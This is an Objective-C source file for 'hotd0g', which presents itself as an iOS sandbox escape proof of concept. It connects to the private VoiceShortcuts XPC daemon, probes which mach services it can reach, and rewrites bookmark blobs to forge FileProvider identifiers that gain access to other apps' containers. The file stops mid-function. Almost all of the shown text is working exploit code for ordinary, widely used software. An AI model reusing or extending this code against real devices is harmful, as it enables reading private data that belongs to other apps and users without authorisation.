//
//  hotd0g.m
//  Hotd0g
//
//  Derived from hotd0g (https://github.com/lostfnm/hotd0g) by Simon Münch
//  (lostfnm), GPL-3.0. The XPC handshake, the bookmark TOC walk,
//  `RebuildWithKey:` and the PhotosFileProvider traversal are the upstream
//  PoC's; the wrapper/browser/probe screens are not carried over. If upstream
//  changes the wire details (the three-argument reply block, the 0x2070 key,
//  the 0x0101 record type), re-copy those pieces by hand rather than editing
//  them here: each is a measured detail, not a preference.
//

/*
     hotd0g - A sandbox escape for iOS 15.0 - 27.3 (RC).
     Copyright (C) 2026 Simon Münch (lostfnm)

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <dlfcn.h>
#import <dirent.h>
#import <errno.h>
#import <sys/mount.h>
#import <sys/stat.h>
#import <sys/syscall.h>
#import <sys/sysctl.h>
#import <mach/mach.h>
#import <stdarg.h>
#include <string.h>
#import <xpc/xpc.h>
#import <unistd.h>

#import "hotd0g.h"

#pragma mark - private symbols

// `sandbox_extension_consume` / `sandbox_extension_release` are not in the
// public SDK. Both are exported by libsystem, but resolving them through
// dlsym keeps the link honest on a system where one of them is gone.
typedef int64_t (*hd_consume_fn)(const char *token);
typedef int (*hd_release_fn)(int64_t handle);

static hd_consume_fn HDConsume(void) {
    static hd_consume_fn fn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ fn = (hd_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume"); });
    return fn;
}

static hd_release_fn HDRelease(void) {
    static hd_release_fn fn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ fn = (hd_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release"); });
    return fn;
}

#pragma mark - the daemon's protocol

/// `resolveBookmarkData:completion:` replies with THREE arguments (wrapper,
/// bookmark, error). The arity is part of the wire signature: a block declared
/// with two arguments makes the daemon's reply fail to decode and the caller
/// sees a misleading 4097 / INTERRUPTED instead of an error.
@protocol HDVoiceShortcuts <NSObject>
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(id wrapper, NSData *bookmark, NSError *error))completion;
@end

#pragma mark - logging

static void (^gLogger)(NSString *) = nil;
static NSLock *LogLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

void hd_set_logger(void (^ _Nullable logger)(NSString *line)) {
    [LogLock() lock];
    gLogger = [logger copy];
    [LogLock() unlock];
}

static void L(NSString *format, ...) {
    [LogLock() lock];
    void (^sink)(NSString *) = gLogger;
    [LogLock() unlock];
    if (!sink) return;
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    sink(line);
}

#pragma mark - paths and read-only facts

static NSString *NormalizedPrivatePath(NSString *path) {
    NSString *standardized = [path stringByStandardizingPath];
    if ([standardized hasPrefix:@"/var/"]) {
        return [@"/private" stringByAppendingString:standardized];
    }
    return standardized;
}

static NSInteger CountEntries(const char *path) {
    DIR *directory = opendir(path);
    if (!directory) return -1;
    NSInteger count = 0;
    struct dirent *entry = NULL;
    while ((entry = readdir(directory))) {
        if (!strcmp(entry->d_name, ".") || !strcmp(entry->d_name, "..")) continue;
        count++;
    }
    closedir(directory);
    return count;
}

static NSDictionary<NSString *, id> *StatPath(NSString *path) {
    const char *cPath = path.fileSystemRepresentation;
    struct stat st;
    BOOL exists = lstat(cPath, &st) == 0;
    int statErrno = exists ? 0 : errno;
    NSMutableDictionary *out = [@{
        @"path": path,
        @"exists": @(exists),
        @"errnoValue": @(statErrno),
    } mutableCopy];
    if (!exists) return out;
    out[@"isDir"] = @(S_ISDIR(st.st_mode));
    out[@"size"] = @((unsigned long long)st.st_size);
    out[@"mode"] = @(st.st_mode & 07777);
    out[@"uid"] = @(st.st_uid);
    out[@"gid"] = @(st.st_gid);
    out[@"inode"] = @((unsigned long long)st.st_ino);
    out[@"mtime"] = @((double)st.st_mtimespec.tv_sec);
    out[@"readable"] = @(access(cPath, R_OK) == 0);
    out[@"writable"] = @(access(cPath, W_OK) == 0);
    BOOL isDir = S_ISDIR(st.st_mode);
    NSInteger entries = isDir ? CountEntries(cPath) : -1;
    out[@"listable"] = @(entries >= 0);
    out[@"entries"] = @(entries);
    return out;
}

NSDictionary<NSString *, id> *hd_stat(NSString *path) {
    return StatPath(NormalizedPrivatePath(path));
}

#pragma mark - connection

static id gConn = nil;
static id<HDVoiceShortcuts> gProxy = nil;
static NSString *gControl = @"";
/// The `NSXPCConnectionOptions` the live connection was built with. A reuse
/// request for a different option set has to rebuild: the option is part of the
/// connection's identity, not a per-call flag.
static NSUInteger gConnOptions = 0;

static NSLock *ConnectLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static void LoadPrivateFrameworks(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (size_t i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        void *handle = dlopen(paths[i], RTLD_NOW);
        L(@"dlopen %s -> %s", strrchr(paths[i], '/') + 1, handle ? "ok" : "failed");
    }
}

/// Set by the connection's own handlers. A connection whose handler fired is a
/// corpse: handing it back on the next call reports the same failure forever,
/// because the control call then never reaches the daemon at all. The flag is a
/// plain int on purpose — the handlers must not take the connect lock (they can
/// run while a caller holds it), and a lost update only costs one extra rebuild.
static int gConnectionBroken = 0;

/// Drop the connection and everything built on it. Safe with no connection.
void hd_disconnect(void) {
    id conn = nil;
    [ConnectLock() lock];
    // Drop the proxy first: messaging it after the connection is invalidated is
    // what makes a later call trap instead of returning an error.
    gProxy = nil;
    conn = gConn;
    gConn = nil;
    gControl = @"";
    gConnectionBroken = 0;
    [ConnectLock() unlock];
    @try {
        [conn invalidate];
    } @catch (NSException *exception) {
        L(@"断开连接时异常：%@", exception.reason ?: @"?");
    }
}

/// Connect once per process. A second call hands back the live proxy: the
/// globals below are what the first proxy was built on, and releasing them
/// under an in-flight call traps.
static NSDictionary<NSString *, id> *Connect(NSUInteger options) {
    if (gConnectionBroken) {
        L(@"上一次连接已被系统断开，重建");
        hd_disconnect();
    }
    if (gProxy && gConn && gConnOptions != options) {
        L(@"连接选项从 %lu 变成 %lu，重建", (unsigned long)gConnOptions,
          (unsigned long)options);
        hd_disconnect();
    }
    [ConnectLock() lock];
    if (gProxy && gConn) {
        [ConnectLock() unlock];
        return @{ @"ok": @YES, @"reused": @YES, @"control": gControl,
                  @"protocolReal": @(NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil) };
    }
    LoadPrivateFrameworks();

    Class connClass = NSClassFromString(@"NSXPCConnection");
    if (!connClass) {
        [ConnectLock() unlock];
        return @{ @"ok": @NO, @"error": @"这台系统上没有 NSXPCConnection" };
    }
    SEL initSelector = NSSelectorFromString(@"initWithMachServiceName:options:");
    if (![connClass instancesRespondToSelector:initSelector]) {
        [ConnectLock() unlock];
        return @{ @"ok": @NO, @"error": @"NSXPCConnection 不再接受 mach service 初始化" };
    }
    IMP initIMP = [connClass instanceMethodForSelector:initSelector];
    id (*initFn)(id, SEL, NSString *, NSUInteger) = (id (*)(id, SEL, NSString *, NSUInteger))initIMP;
    gConn = initFn([connClass alloc], initSelector, @"com.apple.siri.VoiceShortcuts.xpc", options);
    gConnOptions = options;
    if (!gConn) {
        [ConnectLock() unlock];
        return @{ @"ok": @NO, @"error": @"无法创建到 VoiceShortcuts.xpc 的连接" };
    }

    // Build the interface from the daemon's REAL protocol when the framework
    // loaded, so the wire signature cannot be ours to get wrong; the local
    // declaration is the fallback only. Which one was used is logged: a 4097 at
    // the first message reads very differently depending on the answer.
    Protocol *realProtocol = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    NSXPCInterface *interface = realProtocol
        ? [NSXPCInterface interfaceWithProtocol:realProtocol]
        : [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
    L(@"interface: %@", realProtocol ? @"VCVoiceShortcutManagerXPCInterface（系统真实协议）"
                                     : @"本地声明（系统协议没找到）");
    [gConn setRemoteObjectInterface:interface];
    [gConn setInterruptionHandler:^{
        gConnectionBroken = 1;
        L(@"VoiceShortcuts 连接被中断");
    }];
    [gConn setInvalidationHandler:^{
        gConnectionBroken = 1;
        L(@"VoiceShortcuts 连接已失效");
    }];
    [gConn resume];
    L(@"xpc: 已 resume %@（options=%lu）", @"com.apple.siri.VoiceShortcuts.xpc",
      (unsigned long)options);

    gProxy = [gConn remoteObjectProxyWithErrorHandler:^(NSError *error) {
        L(@"VoiceShortcuts 代理错误：%@ %ld %@", error.domain, (long)error.code,
          error.localizedDescription ?: @"");
    }];

    // Control first: if this does not reply, nothing below it means anything.
    __block NSNumber *count = nil;
    __block NSString *controlError = nil;
    dispatch_semaphore_t semaphore = dispatch_semaphore_create(0);
    [gProxy getVoiceShortcutsWithCompletion:^(NSArray *shortcuts, NSError *error) {
        if (shortcuts) count = @(shortcuts.count);
        if (error) controlError = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
        dispatch_semaphore_signal(semaphore);
    }];
    BOOL timedOut = dispatch_semaphore_wait(
        semaphore, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2.0 * NSEC_PER_SEC))) != 0;
    [ConnectLock() unlock];
    if (timedOut) {
        L(@"CONTROL getVoiceShortcuts → 2 秒内没有回应");
        return @{ @"ok": @NO, @"protocolReal": @(realProtocol != nil),
                  @"control": @"no reply within 2s",
                  @"error": @"VoiceShortcuts 的控制调用没有回应" };
    }
    gControl = count ? [NSString stringWithFormat:@"%@ shortcuts", count]
                     : (controlError ?: @"replied");
    L(@"CONTROL getVoiceShortcuts → %@", gControl);
    return @{ @"ok": @YES, @"reused": @NO, @"protocolReal": @(realProtocol != nil),
              @"control": gControl, @"shortcutCount": count ?: @(-1) };
}

/// The XPC entry points, resolved at runtime.
///
/// `xpc_connection_create_mach_service` is declared `unavailable` on iOS in the
/// SDK, but the symbol is in libxpc and this is the only way to ask a question
/// NSXPC cannot answer: does launchd hand out a live connection to this name,
/// or does the connection die before anything is sent? Resolving through dlsym
/// keeps the SDK's availability note out of the way without pretending the call
/// is public API.
typedef xpc_connection_t (*HDXPCCreateFn)(const char *, dispatch_queue_t, unsigned long);
typedef void (*HDXPCSetHandlerFn)(xpc_connection_t, void (^)(xpc_object_t));
typedef void (*HDXPCResumeFn)(xpc_connection_t);
typedef void (*HDXPCCancelFn)(xpc_connection_t);
typedef void (*HDXPCSendFn)(xpc_connection_t, xpc_object_t, dispatch_queue_t,
                            void (^)(xpc_object_t));
typedef xpc_object_t (*HDXPCDictCreateFn)(const void *, const void **, size_t);
typedef void (*HDXPCDictSetStringFn)(xpc_object_t, const char *, const char *);

#define HD_SYMBOL(type, name) ({ \
    static type pointer; \
    static dispatch_once_t once; \
    dispatch_once(&once, ^{ pointer = (type)dlsym(RTLD_DEFAULT, name); }); \
    pointer; \
})

/// One raw connection's fate, in a word.
///
/// The connection is never messaged: a daemon that receives something it cannot
/// decode may close the connection itself, which reads exactly like a service
/// that never started. So the only thing observed is whether the connection
/// survives being resumed, plus the peer pid when it does.
static NSString *HDRawXPCState(NSString *name) {
    HDXPCCreateFn create = HD_SYMBOL(HDXPCCreateFn, "xpc_connection_create_mach_service");
    HDXPCSetHandlerFn setHandler = HD_SYMBOL(HDXPCSetHandlerFn, "xpc_connection_set_event_handler");
    HDXPCResumeFn resume = HD_SYMBOL(HDXPCResumeFn, "xpc_connection_resume");
    HDXPCCancelFn cancel = HD_SYMBOL(HDXPCCancelFn, "xpc_connection_cancel");
    typedef pid_t (*HDPidFn)(xpc_connection_t);
    HDPidFn pidOf = HD_SYMBOL(HDPidFn, "xpc_connection_get_pid");
    if (!create || !setHandler || !resume) return @"symbol-missing";

    xpc_connection_t connection = create(name.UTF8String, NULL, 0);
    if (!connection) return @"create-failed";

    // Nothing is sent on purpose. The question is only whether launchd hands
    // out a connection that stays up; an empty dictionary is not something this
    // daemon can answer, and a peer that closes the connection because of it
    // would read exactly like a service that never started.
    __block NSString *state = @"quiet";
    dispatch_semaphore_t semaphore = dispatch_semaphore_create(0);
    setHandler(connection, ^(xpc_object_t event) {
        if (xpc_get_type(event) == XPC_TYPE_ERROR) {
            state = (event == XPC_ERROR_CONNECTION_INVALID) ? @"invalid"
                : (event == XPC_ERROR_CONNECTION_INTERRUPTED) ? @"interrupted" : @"error";
        } else {
            state = @"message";
        }
        dispatch_semaphore_signal(semaphore);
    });
    resume(connection);
    dispatch_semaphore_wait(semaphore,
                            dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.2 * NSEC_PER_SEC)));
    NSString *result = state;
    if ([result isEqualToString:@"quiet"] && pidOf) {
        pid_t pid = pidOf(connection);
        // A live peer has a pid; 0 means launchd accepted the connection but no
        // process is behind it yet, which is the spawn failure we are hunting.
        result = pid > 0 ? [NSString stringWithFormat:@"quiet(pid %d)", pid] : @"quiet(no pid)";
    }
    if (cancel) cancel(connection);
    return result;
}

typedef kern_return_t (*HDLookupFn)(mach_port_t, const char *, mach_port_t *);

/// `bootstrap_look_up` and the `bootstrap_port` global, resolved at runtime.
///
/// Both are public libSystem symbols, but the header (`servers/bootstrap.h`) and
/// these two names have been drifting in and out of the SDK headers for years;
/// dlsym answers the same question with no header dependency, and a missing
/// symbol is reported instead of failing the build.
static HDLookupFn HDLookup(void) {
    static HDLookupFn function;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        function = (HDLookupFn)dlsym(RTLD_DEFAULT, "bootstrap_look_up");
    });
    return function;
}

static mach_port_t HDBootstrapPort(void) {
    static mach_port_t port;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        mach_port_t *symbol = (mach_port_t *)dlsym(RTLD_DEFAULT, "bootstrap_port");
        port = symbol ? *symbol : MACH_PORT_NULL;
    });
    return port;
}

/// Can this process reach the mach service at all, per service name?
///
/// Two questions in one pass, because they fail differently:
///
///  * `bootstrap_look_up` — is the name registered, and may this process look it
///    up? `registered` / `unknown` / `not-privileged`, with the numeric code.
///  * a raw connection, created and resumed but never messaged — does the
///    connection stay up, and is there a peer process behind it? `quiet(pid N)`
///    means launchd started the job; `quiet(no pid)` means the connection was
///    accepted but nothing came up; `invalid` / `interrupted` mean it was torn
///    down. This is the fact a 4097 cannot state.
static NSDictionary<NSString *, id> *gReachability = nil;

NSDictionary<NSString *, id> *hd_reachability(void) {
    // Cached: the probe calls it before any NSXPC attempt and the log's failure
    // path asks again. Answering twice would spend another 1.2 s per name, and
    // the second answer would describe a daemon the first probe may have
    // disturbed — the first reading is the honest one.
    if (gReachability) return gReachability;
    NSArray<NSString *> *names = @[
        @"com.apple.siri.VoiceShortcuts.xpc",
        @"com.apple.siri.VoiceShortcuts",
        @"com.apple.shortcuts.VoiceShortcuts.xpc",
    ];
    NSMutableArray<NSDictionary *> *rows = [NSMutableArray array];
    HDLookupFn lookup = HDLookup();
    mach_port_t bootstrap = HDBootstrapPort();
    for (NSString *name in names) {
        NSString *state = nil;
        int code = -1;
        if (!lookup) {
            state = @"symbol-missing";
        } else {
            mach_port_t port = MACH_PORT_NULL;
            kern_return_t result = lookup(bootstrap, (const char *)name.UTF8String, &port);
            code = (int)result;
            if (result == KERN_SUCCESS) {
                state = @"registered";
                mach_port_deallocate(mach_task_self(), port);
            } else if (code == 1102) {
                state = @"unknown";
            } else if (code == 1100) {
                state = @"not-privileged";
            } else {
                state = [NSString stringWithFormat:@"lookup-%d", code];
            }
        }
        // Only a name launchd actually registered is worth a connection: the
        // other two are refused at lookup, and a raw connection would only
        // repeat that.
        NSString *raw = [state isEqualToString:@"registered"] ? HDRawXPCState(name) : @"";
        L(@"可达性 %@ → %@（%d），裸连接 %@", name, state, code,
          raw.length ? raw : @"跳过");
        [rows addObject:@{ @"name": name, @"state": state, @"code": @(code),
                           @"raw": raw }];
    }
    gReachability = @{ @"ok": @YES, @"services": rows };
    return gReachability;
}

NSDictionary<NSString *, id> *hd_probe(void) {
    NSDate *startDate = [NSDate date];
    NSMutableArray<NSDictionary *> *attempts = [NSMutableArray array];
    NSDictionary<NSString *, id> *last = nil;

    // Ask the reachability question first, on a daemon that has not seen an
    // NSXPC connection from this process yet: the raw reading is only honest
    // before the attempts below start tearing connections down.
    NSDictionary<NSString *, id> *reachability = hd_reachability();


    // Two attempts: the default connection first, then the privileged option.
    // A cold `siriactionsd` is launched on demand and the first connection can
    // be interrupted before it is listening, while a service that refuses this
    // client refuses both. Which one it was is what the attempt log answers —
    // and the privileged option is the one variable worth flipping on a build
    // where the plain connection is dropped at resume.
    NSArray<NSNumber *> *optionSets = @[ @0, @1 ];
    for (NSUInteger index = 0; index < optionSets.count; index++) {
        int attempt = (int)index + 1;
        NSUInteger options = optionSets[index].unsignedIntegerValue;
        NSDictionary<NSString *, id> *connected = Connect(options);
        BOOL ok = [connected[@"ok"] boolValue];
        [attempts addObject:@{ @"attempt": @(attempt),
                               @"options": @(options),
                               @"ok": @(ok),
                               @"control": connected[@"control"] ?: @"",
                               @"error": connected[@"error"] ?: @"",
                               @"protocolReal": connected[@"protocolReal"] ?: @NO }];
        L(@"握手第 %d/%d 次（options=%lu）：%@", attempt, (int)optionSets.count,
          (unsigned long)options, ok ? @"通过" : (connected[@"error"] ?: @"失败"));
        if (!ok) {
            last = connected;
            // A failed handshake leaves a dead connection behind; drop it so the
            // next attempt builds a new one instead of reusing the corpse.
            hd_disconnect();
            if (attempt < (int)optionSets.count) usleep((useconds_t)(200000 * attempt));
            continue;
        }

        // A real use of the capability, not a version check: grant the
        // containers root read-only and count what comes back. This is the same
        // call the channel makes before every write, so a pass here means the
        // route is alive right now.
        NSDictionary<NSString *, id> *grant = hd_grant(@"/private/var/mobile/Containers/Data/Application");
        int64_t handle = [grant[@"handle"] longLongValue];
        if (handle > 0) hd_release(handle);

        NSMutableDictionary *out = [connected mutableCopy];
        out[@"stage"] = grant[@"ok"] ? @"done" : (grant[@"stage"] ?: @"grant");
        out[@"tokenClass"] = grant[@"tokenClass"] ?: @"none";
        out[@"tokenBytes"] = grant[@"tokenBytes"] ?: @0;
        out[@"entries"] = grant[@"entries"] ?: @(-1);
        out[@"route"] = grant[@"route"] ?: @"";
        out[@"ms"] = @([[NSDate date] timeIntervalSinceDate:startDate] * 1000);
        out[@"attempts"] = attempts;
        out[@"reachability"] = reachability[@"services"] ?: @[];
        if (![grant[@"ok"] boolValue]) {
            out[@"ok"] = @NO;
            out[@"error"] = grant[@"error"] ?: @"授权失败";
        }
        return out;
    }

    NSMutableDictionary *out = [last mutableCopy];
    out[@"ok"] = @NO;
    out[@"stage"] = @"connect";
    out[@"ms"] = @([[NSDate date] timeIntervalSinceDate:startDate] * 1000);
    out[@"attempts"] = attempts;
    out[@"reachability"] = reachability[@"services"] ?: @[];
    return out;
}

#pragma mark - the bookmark blob

static uint32_t BMRead32(NSData *data, NSUInteger offset, BOOL *ok) {
    if (offset + 4 > data.length) { *ok = NO; return 0; }
    uint32_t value = 0;
    [data getBytes:&value range:NSMakeRange(offset, 4)];
    return OSSwapLittleToHostInt32(value);
}

/// Record offset for a TOC key, or UINT32_MAX. Walks the whole TOC chain.
static uint32_t BMKeyOffset(NSData *bookmark, NSUInteger header, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOffset = BMRead32(bookmark, header, &ok);
    int guard = 0;
    while (tocOffset && ok && guard++ < 8) {
        NSUInteger base = header + tocOffset;
        uint32_t next = BMRead32(bookmark, base + 12, &ok);
        uint32_t count = BMRead32(bookmark, base + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger entry = base + 20 + i * 12;
            uint32_t candidate = BMRead32(bookmark, entry, &ok);
            uint32_t offset = BMRead32(bookmark, entry + 4, &ok);
            if (!ok) break;
            if (candidate == key) return offset;
        }
        tocOffset = next;
    }
    return UINT32_MAX;
}

/// Raw bytes of the record a TOC key points at, with its type. Nil when absent.
static NSData *BMRecordFor(NSData *bookmark, uint32_t key, uint32_t *outType) {
    BOOL ok = YES;
    uint32_t header = BMRead32(bookmark, 12, &ok);
    if (!ok) return nil;
    uint32_t offset = BMKeyOffset(bookmark, header, key);
    if (offset == UINT32_MAX) return nil;
    NSUInteger base = header + offset;
    uint32_t length = BMRead32(bookmark, base, &ok);
    uint32_t type = BMRead32(bookmark, base + 4, &ok);
    if (!ok || base + 8 + length > bookmark.length) return nil;
    if (outType) *outType = type;
    return [bookmark subdataWithRange:NSMakeRange(base + 8, length)];
}

/// Appends one record and returns its new offset (relative to the header).
static uint32_t BMAppend(NSMutableData *body, uint32_t type, const void *data, uint32_t length) {
    while (body.length % 4) { uint8_t zero = 0; [body appendBytes:&zero length:1]; }
    uint32_t offset = (uint32_t)body.length;
    uint32_t littleLength = OSSwapHostToLittleInt32(length);
    uint32_t littleType = OSSwapHostToLittleInt32(type);
    [body appendBytes:&littleLength length:4];
    [body appendBytes:&littleType length:4];
    if (length) [body appendBytes:data length:length];
    while (body.length % 4) { uint8_t zero = 0; [body appendBytes:&zero length:1]; }
    return offset;
}

static uint32_t BMEmit(NSData *source, NSUInteger header, uint32_t oldOffset,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOffset, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad);

/// Re-serializes a bookmark, preserving its header and TOC chain. Array records
/// (0x0601) hold child offsets, so children are emitted first and the offsets
/// rewritten afterwards.
static uint32_t BMEmit(NSData *source, NSUInteger header, uint32_t oldOffset,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOffset, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    // The leaf is emitted fresh, at its new length, and must not be memoised
    // against the old offset in case the same string record is shared.
    if (oldOffset == leafOldOffset && leafReplacement) {
        return BMAppend(body, leafType, leafReplacement.bytes,
                        (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOffset)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = header + oldOffset;
    uint32_t length = BMRead32(source, base, &ok);
    uint32_t type = BMRead32(source, base + 4, &ok);
    if (!ok || base + 8 + length > source.length) { *bad = YES; return 0; }

    uint32_t newOffset;
    if (type == 0x0601) {
        NSMutableArray<NSNumber *> *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= length; i += 4) {
            uint32_t child = BMRead32(source, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(BMEmit(source, header, child, body, memo,
                                         leafOldOffset, leafReplacement, leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offsets = [NSMutableData data];
        for (NSNumber *child in children) {
            uint32_t value = OSSwapHostToLittleInt32(child.unsignedIntValue);
            [offsets appendBytes:&value length:4];
        }
        newOffset = BMAppend(body, 0x0601, offsets.bytes, (uint32_t)offsets.length);
    } else {
        newOffset = BMAppend(body, type, (const uint8_t *)source.bytes + base + 8, length);
    }
    memo[@(oldOffset)] = @(newOffset);
    return newOffset;
}

/// Full rebuild replacing ONE TOC key's record wholesale (any length/type), or
/// dropping it when `drop` is set.
static NSData *RebuildWithKey(NSData *source, uint32_t key, NSData *newRecord,
                              uint32_t newType, BOOL drop, NSString **outError) {
    BOOL ok = YES;
    uint32_t header = BMRead32(source, 12, &ok);
    if (!ok || header < 16 || header > source.length) {
        if (outError) *outError = @"bookmark 头部不合法";
        return nil;
    }
    uint32_t targetOffset = BMKeyOffset(source, header, key);
    if (targetOffset == UINT32_MAX && drop) {
        if (outError) *outError = [NSString stringWithFormat:@"bookmark 里没有 0x%04x", key];
        return nil;
    }

    NSMutableArray<NSNumber *> *tocIdentifiers = [NSMutableArray array];
    NSMutableArray<NSMutableArray<NSArray<NSNumber *> *> *> *tocEntries = [NSMutableArray array];
    uint32_t tocOffset = BMRead32(source, header, &ok);
    int guard = 0;
    while (tocOffset && ok && guard++ < 8) {
        NSUInteger base = header + tocOffset;
        uint32_t identifier = BMRead32(source, base + 8, &ok);
        uint32_t next = BMRead32(source, base + 12, &ok);
        uint32_t count = BMRead32(source, base + 16, &ok);
        if (!ok || count > 256) {
            if (outError) *outError = @"bookmark 的 TOC 不合法";
            return nil;
        }
        NSMutableArray<NSArray<NSNumber *> *> *entries = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger entry = base + 20 + i * 12;
            uint32_t entryKey = BMRead32(source, entry, &ok);
            uint32_t entryOffset = BMRead32(source, entry + 4, &ok);
            if (!ok) {
                if (outError) *outError = @"bookmark 的 TOC 条目越界";
                return nil;
            }
            if (drop && entryKey == key) continue;
            [entries addObject:@[ @(entryKey), @(entryOffset) ]];
        }
        [tocIdentifiers addObject:@(identifier)];
        [tocEntries addObject:entries];
        tocOffset = next;
    }
    if (!tocIdentifiers.count) {
        if (outError) *outError = @"bookmark 里没有 TOC";
        return nil;
    }
    if (targetOffset == UINT32_MAX && newRecord) {
        NSMutableArray<NSArray<NSNumber *> *> *primary = tocEntries.firstObject;
        if (primary.count >= 256) {
            if (outError) *outError = @"bookmark 的主 TOC 已满";
            return nil;
        }
        [primary addObject:@[ @(key), @(UINT32_MAX) ]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray<NSMutableArray<NSArray<NSNumber *> *> *> *newEntries = [NSMutableArray array];
    for (NSMutableArray<NSArray<NSNumber *> *> *entries in tocEntries) {
        NSMutableArray<NSArray<NSNumber *> *> *rebuilt = [NSMutableArray array];
        for (NSArray<NSNumber *> *pair in entries) {
            uint32_t entryKey = pair[0].unsignedIntValue;
            uint32_t entryOffset = pair[1].unsignedIntValue;
            uint32_t newOffset = BMEmit(source, header, entryOffset, body, memo,
                                        newRecord ? targetOffset : UINT32_MAX,
                                        newRecord, newType, &bad);
            if (bad) {
                if (outError) *outError = @"bookmark 的记录重排失败";
                return nil;
            }
            [rebuilt addObject:@[ @(entryKey), @(newOffset) ]];
        }
        [newEntries addObject:rebuilt];
    }

    NSMutableArray<NSNumber *> *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t pad = 0; [body appendBytes:&pad length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSMutableArray<NSArray<NSNumber *> *> *entries = newEntries[i];
        uint32_t count = (uint32_t)entries.count;
        uint32_t size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe;
        uint32_t identifier = tocIdentifiers[i].unsignedIntValue;
        uint32_t next = 0;
        uint32_t value = OSSwapHostToLittleInt32(size);        [body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(magic);                 [body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(identifier);            [body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(next);                  [body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(count);                 [body appendBytes:&value length:4];
        for (NSArray<NSNumber *> *pair in entries) {
            value = OSSwapHostToLittleInt32(pair[0].unsignedIntValue);
            [body appendBytes:&value length:4];
            value = OSSwapHostToLittleInt32(pair[1].unsignedIntValue);
            [body appendBytes:&value length:4];
            value = 0;
            [body appendBytes:&value length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOffset = OSSwapHostToLittleInt32(tocOffsets[i + 1].unsignedIntValue);
        [body replaceBytesInRange:NSMakeRange(tocOffsets[i].unsignedIntValue + 12, 4)
                        withBytes:&nextOffset length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32(tocOffsets[0].unsignedIntValue);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *out = [NSMutableData dataWithBytes:source.bytes length:header];
    [out appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)out.length);
    [out replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return out;
}

static NSString *FPIDMake(NSString *blob, NSString *provider, NSString *domain, NSString *item) {
    return [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain, item];
}

#pragma mark - the carrier bookmark

/// A bookmark the app can build itself, whose FileProvider identifier supplies
/// the per-app blob the forged identifier reuses. The blob is the one field
/// that cannot be made up (it is an HMAC the daemon never verifies on this
/// path, but it cannot be invented either), so one readable path is enough for
/// every target.
typedef struct {
    NSData *bookmark;
    NSString *blob;
    NSString *domain;
} HDCarrier;

static BOOL HDLoadCarrier(HDCarrier *outCarrier, NSString **outError) {
    static NSData *cachedBookmark;
    static NSString *cachedBlob;
    static NSString *cachedDomain;
    static BOOL attempted;
    static NSString *cachedError;
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });

    [lock lock];
